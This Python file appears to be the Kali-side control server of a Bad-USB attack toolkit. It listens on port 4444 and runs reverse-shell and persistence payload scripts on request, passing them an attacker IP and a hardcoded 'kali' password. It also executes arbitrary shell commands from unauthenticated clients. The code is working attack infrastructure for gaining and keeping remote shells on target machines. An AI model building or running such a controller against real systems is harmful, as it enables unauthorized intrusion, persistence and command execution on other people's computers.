import socket
import subprocess
import threading
import os
import json
import time

HOST = "0.0.0.0"
PORT = 4444
REPO_DIR = "/tmp/Bad-USB"
PAYLOAD_DIR = os.path.join(REPO_DIR, "payloads")
CONFIG_FILE = os.path.join(REPO_DIR, "config.json")
END_MARKER = b"<<<END_OF_OUTPUT>>>"

# Load config (kali password, etc.)
def load_config():
    default = {"kali_pass": "kali", "target_ip": "192.168.153.129"}
    try:
        with open(CONFIG_FILE) as f:
            return {**default, **json.load(f)}
    except:
        return default

CONFIG = load_config()

def send_json(conn, obj):
    """Send structured JSON response"""
    payload = json.dumps(obj).encode()
    conn.sendall(b"JSON:" + payload + END_MARKER)

def list_payloads():
    try:
        return sorted([f for f in os.listdir(PAYLOAD_DIR) if f.endswith(".sh")])
    except:
        return []

def run_script(script):
    """Run script, return JSON result"""
    path = os.path.join(PAYLOAD_DIR, script)
    if not os.path.exists(path):
        return {"script": script, "status": "error", "error": "Script not found"}

    # Reverse shell scripts run in background
    if "shell" in script or "persist" in script:
        env = os.environ.copy()
        env["KALI_PASS"] = CONFIG["kali_pass"]
        env["ATTACKER_IP"] = CONFIG.get("attacker_ip", "192.168.153.1")
        subprocess.Popen(["bash", path], env=env,
                         stdout=subprocess.DEVNULL,
                         stderr=subprocess.DEVNULL)
        return {
            "script": script,
            "status": "launched",
            "message": f"{script} launched in background. Check Shell Listener tab."
        }

    # Other scripts: wait for completion, parse JSON output
    env = os.environ.copy()
    env["KALI_PASS"] = CONFIG["kali_pass"]
    env["ATTACKER_IP"] = CONFIG.get("attacker_ip", "192.168.153.1")

    try:
        proc = subprocess.run(
            ["bash", path],
            env=env,
            capture_output=True,
            text=True,
            timeout=300  # 5 min max
        )
        stdout = proc.stdout.strip()

        # Try to parse JSON from stdout
        try:
            # Find JSON object in output
            start = stdout.find("{")
            end = stdout.rfind("}") + 1
            if start >= 0 and end > start:
                result = json.loads(stdout[start:end])
                return result
        except json.JSONDecodeError:
            pass

        # Fallback: return raw text
        return {
            "script": script,
            "status": "success",
            "sections": {
                "raw_output": stdout[:5000],
                "stderr": proc.stderr[:2000]
            }
        }
    except subprocess.TimeoutExpired:
        return {"script": script, "status": "timeout", "error": "Script exceeded 300s"}
    except Exception as e:
        return {"script": script, "status": "error", "error": str(e)}

def handle_client(conn, addr):
    print(f"[+] Windows connected: {addr[0]}:{addr[1]}")
    try:
        send_json(conn, {"type": "init", "scripts": list_payloads(), "config": {
            "kali_ip": "192.168.153.129", "attacker_ip": CONFIG.get("attacker_ip")
        }})

        while True:
            data = conn.recv(8192)
            if not data:
                break
            line = data.decode(errors="ignore").strip()
            if not line:
                continue
            print(f"[>] {line}")

            if line == "EXIT":
                send_json(conn, {"type": "bye"})
                break

            elif line == "REFRESH":
                send_json(conn, {"type": "scripts", "scripts": list_payloads()})

            elif line.startswith("RUN "):
                script = line[4:].strip()
                result = run_script(script)
                send_json(conn, {"type": "result", "data": result})

            elif line.startswith("CMD "):
                cmd = line[4:].strip()
                try:
                    r = subprocess.run(cmd, shell=True, capture_output=True,
                                       text=True, timeout=60)
                    out = r.stdout + r.stderr
                    send_json(conn, {
                        "type": "result",
                        "data": {
                            "script": "CMD",
                            "status": "success",
                            "sections": {"command": cmd, "output": out[:5000]}
                        }
                    })
                except Exception as e:
                    send_json(conn, {"type": "error", "error": str(e)})
            else:
                send_json(conn, {"type": "error", "error": "Unknown command"})
    except Exception as e:
        print(f"[-] Error: {e}")
    finally:
        conn.close()
        print(f"[-] Disconnected: {addr}")

def main():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind((HOST, PORT))
    s.listen(1)
    print(f"[*] Kali Server listening on {HOST}:{PORT}")
    print(f"[*] Config: {CONFIG}")
    while True:
        conn, addr = s.accept()
        threading.Thread(target=handle_client, args=(conn, addr), daemon=True).start()

if __name__ == "__main__":
    main()